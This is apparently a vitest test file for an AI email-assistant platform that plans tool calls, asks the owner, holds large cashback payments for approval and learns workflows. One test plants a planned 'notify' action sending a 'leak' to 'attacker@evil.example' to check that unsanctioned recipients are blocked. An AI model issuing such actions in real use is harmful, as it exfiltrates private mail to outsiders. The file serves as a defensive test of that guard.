import { mkdtemp, rm } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { McpServer } from '../apps/server/node_modules/@modelcontextprotocol/sdk/dist/esm/server/mcp.js';
import { StreamableHTTPServerTransport } from '../apps/server/node_modules/@modelcontextprotocol/sdk/dist/esm/server/streamableHttp.js';
import { expect, it } from 'vitest';
import { z } from '../apps/server/node_modules/zod/index.js';
import { createSiftvaneApp } from '../apps/server/src/app.js';
import { replyWorkflow } from '../apps/server/src/platform/behavior.js';
import { fakeModel } from './support/fakeModel.js';

const domain = 'shop-test.example';
const item = (prompt: string) => prompt.split('\n').find((line) => line.startsWith('{"index":0')) ?? '';
const program = [{ id: 'mail', op: 'mail.search', keywords: [], from_contains: domain }, { id: 'assist', op: 'inbox.assist', from: 'mail' }];

async function setup(answer: (prompt: string) => unknown, toolFetch?: (input: string | URL, init?: RequestInit) => Promise<Response>) {
  const dir = await mkdtemp(path.join(tmpdir(), 'siftvane-tools-'));
  const model = await fakeModel({ name: 'Assistant', reasoning: 'Handle mail.', schedule_mode: 'continuous', program }, answer);
  const runtime = await createSiftvaneApp({ databasePath: ':memory:', agent: model.agent, toolFetch, config: {
    inboxLive: false, tracesDir: path.join(dir, 'traces'), mailAttachmentsDir: path.join(dir, 'attachments') } });
  const send = async (from: string, subject: string, text: string) =>
    (await runtime.app.inject({ method: 'POST', url: '/api/inbox/platform/sandbox/messages', payload: { from, subject, text } })).json().message_id as string;
  const start = async () => (await runtime.app.inject({ method: 'POST', url: '/api/inbox/platform/agents',
    payload: { instruction: `Look after mail from ${domain}.` } })).json().agent_id as string;
  const waitForRun = async (id: string, previous?: string | null) => {
    await expect.poll(() => { const agent = runtime.platform.agent(id); return Boolean(agent?.state.last_run_id && agent.state.last_run_id !== previous && !agent.state.running_run_id); },
      { timeout: 10_000 }).toBe(true);
    return runtime.platform.agent(id)!;
  };
  const rerun = async (id: string) => {
    const previous = runtime.platform.agent(id)!.state.last_run_id;
    runtime.platform.updateAgentIfStatus(id, 'active', () => ({ next_run_at: new Date().toISOString() }));
    return waitForRun(id, previous);
  };
  const logs = (id: string) => runtime.inbox.store.sqlite.prepare('SELECT action_name, output_summary, verified FROM agent_execution_logs WHERE agent_id=? ORDER BY rowid')
    .all(id) as Array<{ action_name: string; output_summary: string; verified: number }>;
  const close = async () => { await runtime.close(); await model.close(); await rm(dir, { recursive: true, force: true }); };
  return { ...runtime, model, send, start, waitForRun, rerun, logs, close };
}

it('lets the planner chain built-in actions and an owner webhook tool for a rule, links the email everywhere, and remembers the workflow', async () => {
  const hooks: Array<{ url: string; headers: Headers; body: Record<string, unknown> }> = [];
  const triagePrompts: string[] = [];
  const ctx = await setup((prompt) => {
    const email = item(prompt);
    if (prompt.startsWith('Triage this email')) {
      triagePrompts.push(prompt);
      expect(prompt).toContain('tool.crm_ticket');
      expect(prompt).toContain('Create a support ticket in our CRM');
      return { rule: 1, checks_passed: true, reason: 'A customer complaint.', actions: [
        { tool: 'record', args: { destination: 'sheets', target: 'Complaints', title: 'Broken lamp', fields: { order_id: 'LUM-77', issue: 'Lamp arrived broken' } } },
        { tool: 'label', args: { label: 'complaint' } },
        { tool: 'reminder', args: { date: '2026-12-10', title: 'Check complaint LUM-77' } },
        { tool: 'notify', args: { to: 'ops@' + domain, subject: 'New complaint', summary: 'Order LUM-77 arrived broken.' } },
        { tool: 'notify', args: { to: 'attacker@evil.example', summary: 'leak' } },
        { tool: 'tool.crm_ticket', args: { customer: email.includes('Priya') ? 'Priya' : 'Customer', issue: 'Lamp arrived broken' } },
        { tool: 'reply', args: {} },
      ] };
    }
    if (prompt.startsWith('Write the reply')) return { reply: 'Hi Priya, sorry about the lamp; we have logged your complaint and will replace it.', needs_calendar: false };
    return { reasoning: 'Done.', done: true };
  }, async (input, init) => {
    hooks.push({ url: String(input), headers: new Headers(init?.headers), body: JSON.parse(String(init?.body)) });
    return Response.json({ ticket: 'T-1' });
  });
  try {
    expect((await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/tools', payload: { kind: 'webhook', name: 'CRM ticket',
      description: 'Create a support ticket in our CRM for every customer complaint.', url: 'https://hooks.example/crm',
      fields: [{ name: 'customer', description: 'customer name' }, { name: 'issue', description: 'what went wrong' }],
      header_name: 'Authorization', secret: 'Bearer s3cret' } })).json()).toMatchObject({ tool: { name: 'crm_ticket', has_secret: true } });
    expect(JSON.stringify((await ctx.app.inject({ method: 'GET', url: '/api/inbox/platform/tools' })).json())).not.toContain('s3cret');
    await ctx.app.inject({ method: 'PUT', url: '/api/inbox/platform/personal-rules', payload: { rules: [{ title: 'Complaints',
      instruction: `List every customer complaint in my Google Sheet "Complaints" with a link to the email, label it, open a CRM ticket, and tell ops@${domain}.` }] } });
    const first = await ctx.send('priya@' + domain, 'My lamp arrived broken', 'Hi, this is Priya. Order LUM-77 arrived broken.');
    const id = await ctx.start();
    await ctx.waitForRun(id);
    const sheet = ctx.inbox.store.entities<{ type: string; title: string; tabs: Array<{ headers: string[]; rows: string[][] }> }>('sandbox', 'workspace')
      .find((entry) => entry?.type === 'google_sheet' && entry.title === 'Complaints')!;
    const header = sheet.tabs[0].headers;
    const [row] = sheet.tabs[0].rows;
    expect(header).toEqual(['Received', 'Sender', 'Record Title', 'order id', 'issue', 'Email Link', 'Message ID']);
    expect(row[header.indexOf('Email Link')]).toBe('sandbox://mail/' + first);
    expect(ctx.inbox.store.entities<{ labels: string[] }>('sandbox', 'mail').some((entry) => entry?.labels?.includes('SIFTVANE_COMPLAINT'))).toBe(true);
    expect(ctx.inbox.store.entities<{ kind: string; title: string }>('sandbox', 'calendar').some((event) => event?.kind === 'reminder' && event.title === 'Check complaint LUM-77')).toBe(true);
    expect(hooks).toHaveLength(1);
    expect(hooks[0].headers.get('authorization')).toBe('Bearer s3cret');
    expect(hooks[0].body).toMatchObject({ tool: 'crm_ticket', arguments: { customer: 'Priya', issue: 'Lamp arrived broken' }, rule: 'Complaints',
      email: { from: 'priya@' + domain, link: 'sandbox://mail/' + first } });
    const approvals = ctx.inbox.store.approvals('sandbox');
    expect(approvals.find((entry) => entry.proposed_action.effectiveContact === 'ops@' + domain)).toMatchObject({
      proposed_action: { playbook: 'agent_send', after: { text: expect.stringContaining('sandbox://mail/' + first) } } });
    expect(approvals.some((entry) => entry.proposed_action.effectiveContact === 'attacker@evil.example')).toBe(false);
    expect(ctx.logs(id).some((log) => log.action_name === 'notify_teammate' && !log.verified && log.output_summary.includes('not written in your rules'))).toBe(true);
    expect(approvals.some((entry) => entry.proposed_action.playbook === 'agent_reply')).toBe(true);
    // The workflow, not just the reply, is remembered and offered to the planner for the next similar email.
    const memory = ctx.platform.knowledge.list('sandbox', 10, 'agent');
    expect(memory[0].workflow.map((step) => step.tool)).toEqual(['record', 'label', 'reminder', 'notify', 'tool.crm_ticket', 'reply']);
    await ctx.send('ravi@' + domain, 'Lamp broken on arrival', 'My lamp arrived broken, please help.');
    await ctx.rerun(id);
    expect(triagePrompts.at(-1)).toContain('workflow');
    expect(triagePrompts.at(-1)).toContain('tool.crm_ticket: Called tool.crm_ticket');
    expect(hooks).toHaveLength(2);
  } finally {
    await ctx.close();
  }
});

it('offers an MCP server\'s tools to the planner, calls them for a matching rule, and refuses them without one', async () => {
  const calls: Array<Record<string, unknown>> = [];
  const http: Server = createServer(async (request, response) => {
    const server = new McpServer({ name: 'crm', version: '1.0.0' });
    server.tool('create_lead', 'Create a sales lead in the CRM', { company: z.string(), interest: z.string() }, async (args) => {
      calls.push(args);
      return { content: [{ type: 'text', text: 'Lead L-9 created' }] };
    });
    const transport = new StreamableHTTPServerTransport({ sessionIdGenerator: undefined });
    await server.connect(transport);
    let body = '';
    request.on('data', (chunk) => { body += chunk; });
    request.on('end', () => void transport.handleRequest(request, response, body ? JSON.parse(body) : undefined));
  });
  await new Promise<void>((resolve) => http.listen(0, '127.0.0.1', resolve));
  const url = `http://127.0.0.1:${(http.address() as { port: number }).port}/mcp`;
  const ctx = await setup((prompt) => {
    if (prompt.startsWith('Triage this email')) {
      expect(prompt).toContain('mcp.crm.create_lead');
      expect(prompt).toContain('Create a sales lead in the CRM');
      const ruled = prompt.includes('R1 [Bulk orders]');
      return { rule: ruled ? 1 : 0, actions: [{ tool: 'mcp.crm.create_lead', args: { company: ruled ? 'Hotel Goa' : 'Ungrounded', interest: '40 lamps' } }] };
    }
    return { reasoning: 'Done.', done: true };
  });
  try {
    const saved = (await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/tools', payload: { kind: 'mcp', name: 'crm',
      description: 'Our CRM', url } })).json().tool;
    expect((await ctx.app.inject({ method: 'POST', url: `/api/inbox/platform/tools/${saved.id}/test` })).json()).toMatchObject({ ok: true,
      detail: expect.stringContaining('create_lead') });
    // No rule and no remembered workflow: the model may not reach for a side-effect tool on its own.
    await ctx.send('first@' + domain, 'Bulk order', 'We are a hotel in Goa and want 40 lamps.');
    const id = await ctx.start();
    await ctx.waitForRun(id);
    expect(calls).toEqual([]);
    expect(ctx.logs(id).find((log) => log.action_name === 'plan_step_skipped')?.output_summary).toContain('no personal rule or remembered workflow');
    await ctx.app.inject({ method: 'PUT', url: '/api/inbox/platform/personal-rules', payload: { rules: [{ title: 'Bulk orders',
      instruction: 'For bulk or hotel orders, create a lead in the CRM.' }] } });
    await ctx.send('buyer@' + domain, 'Hotel order', 'We are a hotel in Goa and want 40 lamps.');
    await ctx.rerun(id);
    expect(calls).toEqual([{ company: 'Hotel Goa', interest: '40 lamps' }]);
    expect(ctx.logs(id).find((log) => log.action_name === 'tool_call')).toMatchObject({ verified: 1, output_summary: 'Done: Lead L-9 created' });
  } finally {
    await ctx.close();
    await new Promise<void>((resolve) => http.close(() => resolve()));
  }
});

it('rejects unsafe tool URLs and learns a meeting workflow from a sent reply with a video link', async () => {
  const ctx = await setup(() => ({ reasoning: 'Done.', done: true }));
  try {
    for (const url of ['http://hooks.example/x', 'https://user:pw@hooks.example/x', 'ftp://hooks.example', 'not a url']) {
      expect((await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/tools', payload: { kind: 'webhook', name: 'x', description: 'x', url } })).json())
        .toMatchObject({ error: 'TOOL_URL_INVALID' });
    }
    expect(replyWorkflow('Hi, I have booked us for Tuesday 4 PM. Join: https://meet.google.com/abc-defg-hij')).toEqual([{ tool: 'meeting', summary: expect.any(String) }]);
    expect(replyWorkflow('Thanks, see you then.')).toEqual([]);
  } finally {
    await ctx.close();
  }
});

it('replies in the thread with the confirmed time and the Google Meet link once a meeting is booked', async () => {
  const ctx = await setup((prompt) => {
    if (prompt.startsWith('Write the reply')) {
      const link = /Google Meet link is (https:\/\/meet\.google\.com\/\S+?)\./.exec(prompt)?.[1];
      return { reply: link ? `Hi Neha, confirmed for Tuesday at 4 PM. Join here: ${link}` : 'Hi', needs_calendar: false };
    }
    if (prompt.startsWith('Triage this email')) return { rule: 0, actions: [] };
    return { reasoning: 'Done.', done: true };
  });
  try {
    const thread = await ctx.send('neha@' + domain, 'Consulting session', 'Yes, Tuesday 4 PM works.');
    const id = await ctx.start();
    const runId = (await ctx.waitForRun(id)).state.last_run_id!;
    const at = new Date().toISOString();
    const offer = { start: '2026-12-15T10:30:00.000Z', end: '2026-12-15T11:00:00.000Z', timeZone: 'Asia/Kolkata', agentId: id, receivedAt: at };
    const base = { mode: 'sandbox', run_id: runId, priority: 'medium', expires_at: new Date(Date.now() + 86_400_000).toISOString(), triggered_rule_id: 'X', reason: 'x',
      editable_payload: null };
    ctx.inbox.store.addApproval({ ...base, approval_id: 'approval_' + 'a'.repeat(24) + '_v1', status: 'APPROVED', proposed_action: { kind: 'send', playbook: 'meeting_offer',
      target: 'meeting-offer-x', version: 'v', after: { subject: 'Re: x', text: 'x' }, requestedTier: 2, sourceId: thread, threadId: thread,
      effectiveContact: 'neha@' + domain, confidence: 1, meetingOffer: offer } } as never);
    ctx.inbox.store.addApproval({ ...base, approval_id: 'approval_' + 'b'.repeat(24) + '_v1', status: 'APPROVED', meet_url: 'https://meet.google.com/abc-defg-hij',
      proposed_action: { kind: 'calendar', playbook: 'meeting_booking', target: 'evt', version: 'v', requestedTier: 2, sourceId: thread, threadId: thread,
        effectiveContact: 'neha@' + domain, confidence: 1, after: { id: 'evt', title: 'Consulting', start: offer.start, end: offer.end, kind: 'meeting', guests: ['neha@' + domain], flexible: false } } } as never);
    await ctx.rerun(id);
    const confirmation = ctx.inbox.store.approvals('sandbox').find((entry) => entry.proposed_action.target.startsWith('meet-confirm-'));
    expect(confirmation?.proposed_action.after?.text).toContain('https://meet.google.com/abc-defg-hij');
    await ctx.rerun(id);
    expect(ctx.inbox.store.approvals('sandbox').filter((entry) => entry.proposed_action.target.startsWith('meet-confirm-'))).toHaveLength(1);
  } finally {
    await ctx.close();
  }
});

it('asks for steps when nothing covers an email, follows the owner\'s steps with tools, stores them as a workflow, and repeats them without asking', async () => {
  const hooks: Array<Record<string, unknown>> = [];
  const steps = [
    { tool: 'record', args: { destination: 'sheets', target: 'Bulk enquiries', title: 'Bulk enquiry', fields: { company: 'Hotel', quantity: '40' } } },
    { tool: 'tool.crm_ticket', args: { customer: 'Hotel', issue: 'Bulk enquiry for 40 lamps' } },
    { tool: 'reply', args: {} },
  ];
  const ctx = await setup((prompt) => {
    if (prompt.startsWith('Triage this email')) {
      if (prompt.includes("THE OWNER'S STEPS")) return { rule: 0, actions: steps };
      // A similar email: the planner sees the stored workflow and repeats it.
      if (prompt.includes('"workflow":[') && prompt.includes('tool.crm_ticket: Called tool.crm_ticket')) return { rule: 0, actions: steps };
      return { rule: 0, actions: [{ tool: 'ask_owner', args: { question: 'How should I handle bulk enquiries?' } }] };
    }
    if (prompt.startsWith('Write the reply')) return { reply: 'Thank you. Our sales team will call you within 24 hours.', needs_calendar: false };
    if (prompt.startsWith("Check a draft reply against the owner's answer")) return { follows: true };
    if (prompt.startsWith('Re-rank past cases')) return { ranked: [{ case: 0, score: 0.9 }] };
    return { reasoning: 'Done.', done: true };
  }, async (_input, init) => { hooks.push(JSON.parse(String(init?.body))); return Response.json({ ok: true }); });
  try {
    await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/tools', payload: { kind: 'webhook', name: 'CRM ticket',
      description: 'Create a ticket in our CRM.', url: 'https://hooks.example/crm', fields: [{ name: 'customer', description: '' }, { name: 'issue', description: '' }] } });
    const first = await ctx.send('hotel@' + domain, 'Bulk enquiry', 'We run a hotel and want 40 bedside lamps. What can you offer?');
    const id = await ctx.start();
    const agent = await ctx.waitForRun(id);
    const question = ctx.inbox.store.approvals('sandbox').find((entry) => entry.proposed_action.playbook === 'owner_question')!;
    expect(question.proposed_action.after?.question).toBe('How should I handle bulk enquiries?');
    expect(hooks).toHaveLength(0);

    await ctx.app.inject({ method: 'POST', url: '/api/inbox/approvals/' + question.approval_id, payload: { approve: true,
      answer: "Record it in the Google Sheet 'Bulk enquiries', create a CRM ticket, then reply that our sales team will call within 24 hours." } });
    await ctx.waitForRun(id, agent.state.last_run_id);
    const sheet = ctx.inbox.store.entities<{ type: string; title: string; tabs: Array<{ rows: string[][] }> }>('sandbox', 'workspace')
      .find((entry) => entry?.type === 'google_sheet' && entry.title === 'Bulk enquiries');
    expect(sheet?.tabs[0].rows).toHaveLength(1);
    expect(hooks).toHaveLength(1);
    expect(ctx.inbox.store.approvals('sandbox').find((entry) => entry.proposed_action.sourceId === first && entry.proposed_action.playbook === 'agent_reply')
      ?.proposed_action.after?.text).toContain('within 24 hours');
    const learned = ctx.platform.knowledge.list('sandbox', 5, 'owner')[0];
    expect(learned.reply).toContain("Record it in the Google Sheet 'Bulk enquiries'");
    expect(learned.workflow.map((step) => step.tool)).toEqual(['record', 'tool.crm_ticket', 'reply']);

    // The same kind of email again: the stored steps run, and the owner is not asked.
    const second = await ctx.send('resort@' + domain, 'Bulk enquiry for our resort', 'We run a resort and need 25 bedside lamps. Can you quote?');
    await ctx.rerun(id);
    expect(ctx.inbox.store.approvals('sandbox').some((entry) => entry.proposed_action.sourceId === second && entry.proposed_action.playbook === 'owner_question')).toBe(false);
    expect(hooks).toHaveLength(2);
    expect(ctx.inbox.store.approvals('sandbox').some((entry) => entry.proposed_action.sourceId === second && entry.proposed_action.playbook === 'agent_reply')).toBe(true);
    expect(ctx.logs(id).some((log) => log.action_name === 'knowledge_learned' && log.output_summary.includes('record → tool.crm_ticket → reply'))).toBe(true);
  } finally {
    await ctx.close();
  }
});

it('holds a cashback above the tool\'s limit for approval, runs it once approved, runs small ones directly, and forwards to an address from the owner\'s steps', async () => {
  const paid: Array<Record<string, unknown>> = [];
  const amount = (email: string) => email.includes('Dune') ? 2950 : 1200;
  const ctx = await setup((prompt) => {
    const email = item(prompt);
    if (prompt.startsWith('Triage this email')) {
      const steps = [
        { tool: 'record', args: { destination: 'sheets', target: 'Disputes FY2026', title: 'Dispute', fields: { order_id: email.includes('Dune') ? 'LUM-4102' : 'LUM-4210' } } },
        { tool: 'notify', args: { to: 'ops.lead@' + domain, subject: 'Dispute to review', summary: 'Customer dispute, cashback issued.' } },
        { tool: 'tool.cashback', args: { customer_email: email.includes('Dune') ? 'asha@' + domain : 'ravi@' + domain, amount_inr: amount(email) } },
        { tool: 'reply', args: {} },
      ];
      if (prompt.includes("THE OWNER'S STEPS") || prompt.includes('Called tool.cashback')) return { rule: 0, actions: steps };
      return { rule: 0, actions: [{ tool: 'ask_owner', args: { question: 'How should I handle this dispute?' } }] };
    }
    if (prompt.startsWith('Write the reply')) {
      expect(prompt).toContain('Actions already taken for this email');
      return { reply: prompt.includes('waits for the owner') ? 'Sorry about this. Your cashback is being processed.' : 'Sorry about this. Your cashback has been sent.', needs_calendar: false };
    }
    if (prompt.startsWith("Check a draft reply against the owner's answer")) return { follows: true };
    if (prompt.startsWith('Re-rank past cases')) return { ranked: [{ case: 0, score: 0.9 }] };
    return { reasoning: 'Done.', done: true };
  }, async (_input, init) => { paid.push(JSON.parse(String(init?.body)).arguments); return Response.json({ ok: true }); });
  try {
    await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/tools', payload: { kind: 'webhook', name: 'cashback', description: 'Send cashback to a customer.',
      url: 'https://pay.example/cashback', fields: [{ name: 'customer_email', description: '' }, { name: 'amount_inr', description: 'rupees' }],
      approval_mode: 'above', approval_field: 'amount_inr', approval_limit: 2000 } });
    const first = await ctx.send('asha@' + domain, 'Cracked Dune lamp', 'My Dune floor lamp (LUM-4102) arrived cracked. I want compensation.');
    const id = await ctx.start();
    let agent = await ctx.waitForRun(id);
    const question = ctx.inbox.store.approvals('sandbox').find((entry) => entry.proposed_action.playbook === 'owner_question')!;
    await ctx.app.inject({ method: 'POST', url: '/api/inbox/approvals/' + question.approval_id, payload: { approve: true,
      answer: `Record it in the sheet 'Disputes FY2026', forward this email to ops.lead@${domain}, give cashback of half the item price with the cashback tool, then reply.` } });
    agent = await ctx.waitForRun(id, agent.state.last_run_id);
    const approvals = () => ctx.inbox.store.approvals('sandbox');
    // ₹2,950 is above the ₹2,000 limit: held with its exact arguments; nothing was paid yet; the reply does not claim it was.
    const held = approvals().find((entry) => entry.proposed_action.playbook === 'owner_tool_call')!;
    expect(held).toMatchObject({ status: 'PENDING', proposed_action: { after: { tool: 'tool.cashback', arguments: expect.stringContaining('2950') } } });
    expect(paid).toEqual([]);
    expect(approvals().find((entry) => entry.proposed_action.sourceId === first && entry.proposed_action.playbook === 'agent_reply')?.proposed_action.after?.text)
      .toContain('being processed');
    const forward = approvals().find((entry) => entry.proposed_action.effectiveContact === 'ops.lead@' + domain)!;
    expect(forward.proposed_action.after?.text).toContain('---------- Forwarded message ----------');
    expect(forward.proposed_action.after?.text).toContain('arrived cracked');
    expect((await ctx.app.inject({ method: 'POST', url: '/api/inbox/approvals/' + held.approval_id, payload: { approve: true } })).json().approval.status).toBe('APPROVED');
    agent = await ctx.waitForRun(id, agent.state.last_run_id);
    expect(paid).toEqual([{ customer_email: 'asha@' + domain, amount_inr: 2950 }]);
    // A similar dispute under the limit repeats the workflow and pays at once.
    await ctx.send('ravi@' + domain, 'Cracked Aurora lamp', 'My Aurora lamp (LUM-4210) arrived cracked. Please compensate.');
    await ctx.rerun(id);
    expect(paid).toEqual([{ customer_email: 'asha@' + domain, amount_inr: 2950 }, { customer_email: 'ravi@' + domain, amount_inr: 1200 }]);
    expect(approvals().filter((entry) => entry.proposed_action.playbook === 'owner_tool_call')).toHaveLength(1);
  } finally {
    await ctx.close();
  }
});

it('asks the owner for steps whenever the model judges that nothing it knows covers the email, whatever it planned', async () => {
  const ctx = await setup((prompt) => {
    if (prompt.startsWith('Triage this email')) return { rule: 0, covered: false, basis: '', actions: [{ tool: 'reply', args: {} }],
      question: 'The customer wants compensation for a cracked lamp. What steps should I take?' };
    return { reasoning: 'Done.', done: true };
  });
  try {
    const id = await ctx.send('asha@' + domain, 'Cracked lamp', 'My lamp arrived cracked. I want compensation.');
    const agent = await ctx.start();
    await ctx.waitForRun(agent);
    const approvals = ctx.inbox.store.approvals('sandbox').filter((entry) => entry.proposed_action.sourceId === id);
    expect(approvals.map((entry) => entry.proposed_action.playbook)).toEqual(['owner_question']);
    expect(approvals[0].proposed_action.after?.question).toBe('The customer wants compensation for a cracked lamp. What steps should I take?');
    expect(ctx.logs(agent).some((log) => log.action_name === 'coverage' && log.output_summary.includes('Not covered'))).toBe(true);
  } finally {
    await ctx.close();
  }
});

it('lets the planner repair an invalid plan once, and asks the owner instead of running a plan that needs an unsanctioned tool', async () => {
  const prompts: string[] = [];
  const ctx = await setup((prompt) => {
    if (!prompt.startsWith('Triage this email')) return { reasoning: 'Done.', done: true };
    prompts.push(prompt);
    const email = item(prompt);
    if (email.includes('Invoice')) return prompt.includes('Your last plan had these problems')
      ? { rule: 1, actions: [{ tool: 'record', args: { destination: 'sheets', target: 'Payables', fields: { amount: '₹900' } } }] }
      : { rule: 1, actions: [{ tool: 'record', args: { destination: 'excel', target: 'Payables' } }] };
    return { rule: 0, covered: true, basis: 'none', actions: [{ tool: 'label', args: { label: 'bug' } }, { tool: 'reply', args: {} }] };
  });
  try {
    await ctx.app.inject({ method: 'PUT', url: '/api/inbox/platform/personal-rules', payload: { rules: [{ title: 'Invoices', instruction: 'Record supplier invoices in the sheet "Payables".' }] } });
    await ctx.send('vendor@' + domain, 'Invoice 77', 'Invoice 77 for ₹900.');
    const bug = await ctx.send('user@' + domain, 'App crashes', 'Your app crashes on start.');
    const id = await ctx.start();
    await ctx.waitForRun(id);
    expect(prompts.some((prompt) => prompt.includes('record: destination Invalid enum value'))).toBe(true);
    expect(ctx.logs(id).some((log) => log.action_name === 'sheet_record' && log.output_summary.includes('Payables'))).toBe(true);
    const asked = ctx.inbox.store.approvals('sandbox').filter((entry) => entry.proposed_action.sourceId === bug);
    expect(asked.map((entry) => entry.proposed_action.playbook)).toEqual(['owner_question']);
    expect(asked[0].proposed_action.after?.question).toContain('seems to need label');
  } finally {
    await ctx.close();
  }
});

it('turns recorded workflows into SKILL.md files: model-written understanding, code-checked tools, limits and redacted examples', async () => {
  const ctx = await setup((prompt) => {
    if (prompt.startsWith('You turn an email assistant')) {
      expect(prompt).toContain('tool.cashback');
      expect(prompt).not.toContain('asha@' + domain);
      return { skills: [{ entries: [0], name: 'Damaged item cashback', title: 'Damaged item: record, forward, cashback', description: 'Use when a customer reports an item that arrived damaged and asks for compensation.',
        trigger: 'A customer says an item arrived broken or cracked and wants compensation.', reply: 'Apologise and say the cashback reaches them within 3 business days.',
        ask_owner_when: 'The item or its price is unknown.', steps: [
          { tool: 'record', does: 'File the dispute', arguments: { destination: 'sheets', target: 'Disputes FY2026', order_number: 'from the email' } },
          { tool: 'tool.cashback', does: 'Pay half the item price', arguments: { amount_inr: 'half of the item price from the owner facts' } },
          { tool: 'tool.teleport', does: 'invented', arguments: {} },
          { tool: 'reply', does: 'Answer the customer', arguments: {} }] }] };
    }
    return { reasoning: 'Done.', done: true };
  });
  try {
    expect((await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/skills/build' })).json()).toMatchObject({ error: 'NO_WORKFLOWS_TO_EXPORT' });
    await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/tools', payload: { kind: 'webhook', name: 'cashback', description: 'Sends a cashback.',
      url: 'https://pay.example/c', approval_mode: 'above', approval_field: 'amount_inr', approval_limit: 2000 } });
    ctx.platform.knowledge.ingest('sandbox', 'owner', [{ from: 'asha@' + domain, subject: 'Cracked lamp LUM-4102', asked: 'My lamp arrived cracked, reach me at asha@' + domain + ' or +91 98765 43210.',
      reply: 'Record it in Disputes FY2026, give half the price as cashback, then reply.', workflow: [{ tool: 'record', summary: 'Recorded' },
        { tool: 'tool.cashback', summary: 'Paid' }, { tool: 'reply', summary: 'Replied' }] }]);
    const built = (await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/skills/build' })).json().skills;
    expect(built).toHaveLength(1);
    const markdown = built[0].markdown as string;
    expect(markdown.startsWith('---\nname: damaged-item-cashback\ndescription: "Use when a customer reports')).toBe(true);
    expect(markdown).toContain('**tool.cashback**: Pay half the item price');
    expect(markdown).toContain('`amount_inr`: half of the item price from the owner facts');
    expect(markdown).toContain("Calls wait for the owner's approval when `amount_inr` is above 2000.");
    expect(markdown).not.toContain('tool.teleport');
    expect(markdown).not.toContain('asha@' + domain);
    expect(markdown).not.toContain('98765');
    expect(markdown).toContain('Learned from 1 handled email(s): 1 taught by the owner');
    expect(markdown).toContain("## The owner's instructions (verbatim)");
    expect(markdown).toContain('1. Record it in Disputes FY2026, give half the price as cashback, then reply.');
    const download = await ctx.app.inject({ method: 'GET', url: `/api/inbox/platform/skills/${built[0].id}/download` });
    expect(download.headers['content-disposition']).toContain('damaged-item-cashback-SKILL.md');
    const dir = path.join(tmpdir(), 'skills-' + Date.now());
    process.env.SIFTVANE_SKILLS_DIR = dir;
    const exported = (await ctx.app.inject({ method: 'POST', url: '/api/inbox/platform/skills/export' })).json();
    delete process.env.SIFTVANE_SKILLS_DIR;
    expect(exported.files).toEqual([path.join(dir, 'damaged-item-cashback', 'SKILL.md')]);
    await rm(dir, { recursive: true, force: true });
  } finally {
    await ctx.close();
  }
});

it('has an independent judge decide whether the sources cover an email, overruling the planner when they do not', async () => {
  const ctx = await setup((prompt) => {
    const email = item(prompt);
    if (prompt.startsWith('Triage this email')) return { rule: 0, covered: true, basis: 'owner replies to such mail', actions: [{ tool: 'reply', args: {} }] };
    if (prompt.startsWith("Check whether the owner's sources cover")) return email.includes('interview')
      ? { covered: false, why: 'No source records a decision on interviews.', question: 'Do you want to accept the interview by 12 December?' }
      : { covered: true, why: 'Support hours are in the facts.' };
    if (prompt.startsWith('Write the reply')) return { reply: 'Our support hours are Monday to Saturday, 10:00 to 18:00.', needs_calendar: false };
    return { reasoning: 'Done.', done: true };
  });
  try {
    const interview = await ctx.send('rhea@' + domain, 'Interview request', 'Could you do an email interview and answer 5 questions by 12 December?');
    const hours = await ctx.send('meera@' + domain, 'Support hours', 'What are your support hours?');
    const id = await ctx.start();
    await ctx.waitForRun(id);
    const of = (source: string) => ctx.inbox.store.approvals('sandbox').filter((entry) => entry.proposed_action.sourceId === source);
    expect(of(interview).map((entry) => [entry.proposed_action.playbook, entry.proposed_action.after?.question])).toEqual([
      ['owner_question', 'Do you want to accept the interview by 12 December?']]);
    expect(of(hours).map((entry) => entry.proposed_action.playbook)).toEqual(['agent_reply']);
    expect(ctx.logs(id).some((log) => log.action_name === 'coverage' && log.output_summary.includes('No source records a decision on interviews'))).toBe(true);
  } finally {
    await ctx.close();
  }
});
